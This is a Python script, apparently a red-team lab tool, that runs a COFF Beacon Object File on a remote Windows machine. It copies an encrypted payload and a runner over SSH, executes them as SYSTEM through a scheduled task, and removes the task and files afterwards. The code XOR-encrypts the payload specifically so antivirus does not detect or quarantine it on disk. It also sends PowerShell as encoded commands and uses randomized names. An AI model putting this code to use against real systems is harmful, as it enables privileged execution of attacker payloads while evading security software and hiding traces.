#!/usr/bin/env python3
"""Run a COFF x64 BOF (.o) on a Windows lab host via SSH + Scheduled Task as SYSTEM (no C2 session needed).

Encrypts the .o with a random 16-byte XOR key so AV static/quarantine rules on disk do not block
reading the .o; coff_runner.exe decrypts it only in RAM before mapping.

Usage:
  python3 run_bof_w11.py <bof.o> <args.bin> [--ssh-host w11] [--ssh-key PATH] [--user SYSTEM] [--timeout 45]
"""
from __future__ import annotations

import argparse
import base64
import os
import secrets
import subprocess
import sys
import time
from pathlib import Path

RUNNER_LOCAL = Path(__file__).resolve().parent / "coff_runner.exe"


def ssh_base(host: str, key: str | None) -> list[str]:
    base = ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=14", "-o", "StrictHostKeyChecking=no"]
    if key:
        base += ["-i", key, "-o", "IdentitiesOnly=yes"]
    return base + [host]


def run_ps(host: str, key: str | None, ps_code: str, timeout_s: int = 40) -> str:
    b64 = base64.b64encode(ps_code.encode("utf-16-le")).decode()
    cmd = ssh_base(host, key) + ["powershell", "-NoProfile", "-EncodedCommand", b64]
    for _ in range(5):
        try:
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_s)
            out = p.stdout or ""
            if out.strip():
                return out
        except subprocess.TimeoutExpired:
            pass
        time.sleep(2)
    return ""


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("bof", type=Path)
    ap.add_argument("args_bin", type=Path)
    ap.add_argument("--ssh-host", default="w11")
    ap.add_argument("--ssh-key", default=None)
    ap.add_argument("--user", default="SYSTEM")
    ap.add_argument("--timeout", type=int, default=50)
    ns = ap.parse_args()

    if not RUNNER_LOCAL.is_file():
        sys.exit(f"missing runner binary: {RUNNER_LOCAL} (compile coff_runner.c first)")

    tag = f"{int(time.time()) % 1000000:x}{secrets.token_hex(2)}"
    work = r"C:\ProgramData\ddrun"
    r_name = f"runner_{tag}.exe"
    o_name = f"bof_{tag}.enc"
    a_name = f"args_{tag}.bin"
    out_name = f"out_{tag}.txt"

    key = secrets.token_bytes(16)
    raw_bof = ns.bof.read_bytes()
    enc_bof = bytes(b ^ key[i % 16] for i, b in enumerate(raw_bof))

    tmp_local = Path(f"/tmp/ddrun_{tag}")
    tmp_local.mkdir(parents=True, exist_ok=True)
    (tmp_local / r_name).write_bytes(RUNNER_LOCAL.read_bytes())
    (tmp_local / o_name).write_bytes(enc_bof)
    (tmp_local / a_name).write_bytes(ns.args_bin.read_bytes())

    # Ensure work dir exists via cmd (fast, no PS module load)
    run_ps(ns.ssh_host, ns.ssh_key, f"New-Item -ItemType Directory -Path '{work}' -Force | Out-Null; Write-Output 'DIR_OK'")

    files_ok = False
    for _ in range(6):
        cmd = ["scp", "-o", "BatchMode=yes", "-o", "ConnectTimeout=15", "-o", "StrictHostKeyChecking=no"]
        if ns.ssh_key:
            cmd += ["-i", ns.ssh_key, "-o", "IdentitiesOnly=yes"]
        cmd += [str(tmp_local / r_name), str(tmp_local / o_name), str(tmp_local / a_name), f"{ns.ssh_host}:{work.replace(chr(92), '/')}/"]
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=45)
            if r.returncode == 0:
                files_ok = True
                break
        except subprocess.TimeoutExpired:
            pass
        time.sleep(2)
    if not files_ok:
        sys.exit("error: scp failed after retries")

    r_path = f"{work}\\{r_name}"
    o_path = f"{work}\\{o_name}"
    a_path = f"{work}\\{a_name}"
    out_path = f"{work}\\{out_name}"

    arg_line = f'{o_path} {a_path} {out_path} {key.hex()}'
    ps_run = f"""
$ErrorActionPreference = 'SilentlyContinue'
Remove-Item '{out_path}' -Force
$act = New-ScheduledTaskAction -Execute '{r_path}' -Argument '{arg_line}'
$prin = New-ScheduledTaskPrincipal -UserId '{ns.user}' -RunLevel Highest -LogonType ServiceAccount
$trig = New-ScheduledTaskTrigger -Once -At (Get-Date).AddHours(2)
$set = New-ScheduledTaskSettingsSet -ExecutionTimeLimit (New-TimeSpan -Minutes 5)
Register-ScheduledTask -TaskName 'DdRun_{tag}' -Action $act -Principal $prin -Trigger $trig -Settings $set -Force | Out-Null
Start-ScheduledTask -TaskName 'DdRun_{tag}'
Write-Output 'STARTED'
"""
    out = run_ps(ns.ssh_host, ns.ssh_key, ps_run)
    if "STARTED" not in out:
        print("warning: task start response uncertain, polling output file anyway...", file=sys.stderr)

    deadline = time.time() + ns.timeout
    result = ""
    while time.time() < deadline:
        time.sleep(2)
        ps_read = f"if (Test-Path '{out_path}') {{ Get-Content '{out_path}' -Raw }}"
        txt = run_ps(ns.ssh_host, ns.ssh_key, ps_read, timeout_s=30)
        if "go() returned cleanly" in txt or "[RUNNER]" in txt and ("returned" in txt or "failed" in txt or "unsupported" in txt or "error" in txt.lower()):
            result = txt
            break
        if txt.strip() and "calling go()" in txt:
            # task may still be running; keep polling briefly until 'returned'
            pass

    ps_clean = f"""
Unregister-ScheduledTask -TaskName 'DdRun_{tag}' -Confirm:$false -ErrorAction SilentlyContinue
Remove-Item '{r_path}','{o_path}','{a_path}' -Force -ErrorAction SilentlyContinue
Write-Output 'CLEANED'
"""
    run_ps(ns.ssh_host, ns.ssh_key, ps_clean, timeout_s=30)
    try:
        import shutil
        shutil.rmtree(tmp_local)
    except Exception:
        pass

    if result:
        print(result.strip())
        return 0
    print(f"[run_bof] timeout ({ns.timeout}s) waiting for output; task left clean attempt made", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
